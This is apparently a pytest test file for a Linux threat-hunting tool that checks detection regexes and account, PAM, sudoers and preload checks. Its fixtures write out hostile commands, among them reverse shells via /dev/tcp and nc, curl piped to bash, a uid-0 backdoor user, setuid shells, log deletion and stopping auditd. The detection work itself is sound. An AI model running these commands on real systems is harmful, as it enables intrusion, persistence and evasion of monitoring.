import pytest

from cinder import hunt
from cinder.hunt import Result

INDICATORS = {i.id: i for i in hunt.load_indicators()}

HITS = [
    ("CIN-I001", "*/5 * * * * root curl -fsSL http://x/u.sh | bash"),
    ("CIN-I001", "wget -qO- http://x/a | sudo sh"),
    ("CIN-I002", "curl http://x/p -o /dev/shm/p"),
    ("CIN-I003", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
    ("CIN-I004", "nc -e /bin/sh 10.0.0.1 4444"),
    ("CIN-I004", "ncat -c bash 10.0.0.1 4444"),
    ("CIN-I005", "python3 -c 'import socket,os,pty;s=socket.socket()'"),
    ("CIN-I006", "echo Y3VybA== | base64 -d | bash"),
    ("CIN-I007", "ExecStart=/tmp/.x/agent"),
    ("CIN-I007", "nohup /dev/shm/miner &"),
    ("CIN-I007", "* * * * * root /var/tmp/job"),
    ("CIN-I008", "export LD_PRELOAD=/lib/evil.so"),
    ("CIN-I009", "unset HISTFILE"),
    ("CIN-I010", "chattr +i /etc/passwd"),
    ("CIN-I011", "systemctl stop auditd"),
    ("CIN-I012", "./x -o stratum+tcp://pool:3333"),
    ("CIN-I013", "echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys"),
    ("CIN-I014", "useradd -o -u 0 backdoor"),
    ("CIN-I015", "chmod 4755 /tmp/sh"),
    ("CIN-I015", "chmod u+s /tmp/sh"),
    ("CIN-I016", "rm -f /var/log/auth.log"),
    ("CIN-I017", "./linpeas.sh"),
]

BENIGN = [
    "find /tmp -type f -mtime +7 -delete",
    "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )",
    "ExecStart=/usr/lib/systemd/systemd-logind",
    "curl -fsSL https://example.org/key.gpg -o /usr/share/keyrings/example.gpg",
    "chmod 755 /usr/local/bin/tool",
    "HISTSIZE=1000",
    "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin",
]


@pytest.mark.parametrize(("rule", "line"), HITS)
def test_indicator_fires(rule, line):
    assert INDICATORS[rule].regex.search(line), f"{rule} missed: {line}"


@pytest.mark.parametrize("line", BENIGN)
def test_benign_lines_are_quiet(line):
    hits = [i.id for i in INDICATORS.values() if i.regex.search(line)]
    assert not hits, f"{hits} on benign line: {line}"


def test_indicator_maps_location_technique_and_skips_comments(tree):
    tree.file("/etc/cron.d/job", "# curl http://x | sh\n* * * * * root curl http://x | sh\n")
    result = Result()
    hunt.check_indicators(tree.root, result, list(INDICATORS.values()))
    [finding] = result.findings
    assert finding.line == 2
    assert "T1053.003" in finding.techniques and "T1105" in finding.techniques


def test_accounts(tree):
    tree.file(
        "/etc/passwd",
        "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\nsvc:x:998:998::/srv:/bin/bash\nnopw:x:1001:1001::/home/nopw:/bin/bash\n",
    )
    tree.file("/etc/shadow", "root:$y$j9T$abc:1::::::\ntoor:!:1::::::\nsvc:$6$salt$hash:1::::::\nnopw::1::::::\n")
    result = Result()
    hunt.check_accounts(tree.root, result)
    rules = {f.rule for f in result.findings}
    assert {"CIN-A001", "CIN-A002", "CIN-A004", "CIN-A005"} <= rules


def test_pam_permit_only_in_login_stacks(tree):
    tree.file("/etc/pam.d/system-services", "auth sufficient pam_permit.so\n")
    tree.file("/etc/pam.d/sshd", "auth [success=done default=ignore] pam_permit.so\n")
    result = Result()
    hunt.check_pam(tree.root, result, hunt.integrity.PackageDB())
    assert [f.path for f in result.findings if f.rule == "CIN-M001"] == ["/etc/pam.d/sshd"]


def test_sudoers_and_preload(tree):
    tree.file("/etc/sudoers.d/x", "# bob ALL=(ALL) NOPASSWD: ALL\nbob ALL=(ALL) NOPASSWD: ALL\n")
    tree.file("/etc/ld.so.preload", "/lib/libhide.so\n")
    result = Result()
    hunt.check_sudoers(tree.root, result)
    hunt.check_preload(tree.root, result)
    assert [(f.rule, f.line) for f in result.findings] == [("CIN-S002", 2), ("CIN-P001", 1)]


def test_ssh_key_fingerprint_matches_openssh(tree):
    # value printed by `ssh-keygen -lf` for this key
    blob = "AAAAC3NzaC1lZDI1NTE5AAAAIPr5FEjq038WLLZkzhtCrocaBfC4UmQW8ICc8AzaIwtm"
    assert hunt._fingerprint(blob) == "SHA256:PWhMRayMTGWAVwSZ4Fedo2p0sQOsWWoLJX2zjo3DBkg"


def test_temp_hits_are_grouped():
    from cinder.model import Finding

    hits = [
        Finding("CIN-F004", "ELF executable in a temp directory", "high", ["T1105"], f"/tmp/venv/lib/m{i}.so")
        for i in range(9)
    ]
    hits.append(Finding("CIN-F004", "ELF executable in a temp directory", "high", ["T1105"], "/tmp/xmrig"))
    grouped = hunt._group_temp(hits)
    assert len(grouped) == 2
    assert any("9 files under /tmp/venv" in (f.evidence or "") for f in grouped)
    assert any(f.path == "/tmp/xmrig" for f in grouped)
